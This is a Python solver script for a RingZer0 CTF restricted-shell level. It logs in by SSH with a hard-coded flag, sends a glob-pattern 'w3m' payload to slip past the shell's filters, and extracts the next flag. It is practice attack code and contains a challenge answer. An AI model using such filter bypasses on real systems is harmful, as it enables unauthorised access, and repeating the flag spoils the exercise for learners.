#!/usr/bin/env python3
import re
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10253
USER = "level6"
PASSWORD = "FLAG-PcttpB5gR3faGUnuf6i1VP90ZMj42IEn"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")


def read_some(chan, seconds=1.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.6
        time.sleep(0.05)
    return "".join(chunks)


def main():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOST, port=PORT, username=USER, password=PASSWORD, look_for_keys=False, allow_agent=False, timeout=20)
    chan = client.invoke_shell(term="xterm", width=180, height=60)
    transcript = [read_some(chan, 3.0)]
    payload = "w3m [a-z][a-z][a-z][a-z].[a-z][a-z][a-z]"
    chan.sendall(payload + "\n")
    transcript.append(f"$ {payload}\n")
    transcript.append(read_some(chan, 4.0))
    chan.sendall("\x1b:q!\n")
    transcript.append(read_some(chan, 1.0))
    chan.close()
    client.close()
    text = "".join(transcript)
    print(text, end="")
    flags = FLAG_RE.findall(text)
    if flags:
        print(f"LEVEL6_FLAG={flags[-1]}")
        return 0
    print("NO_FLAG")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
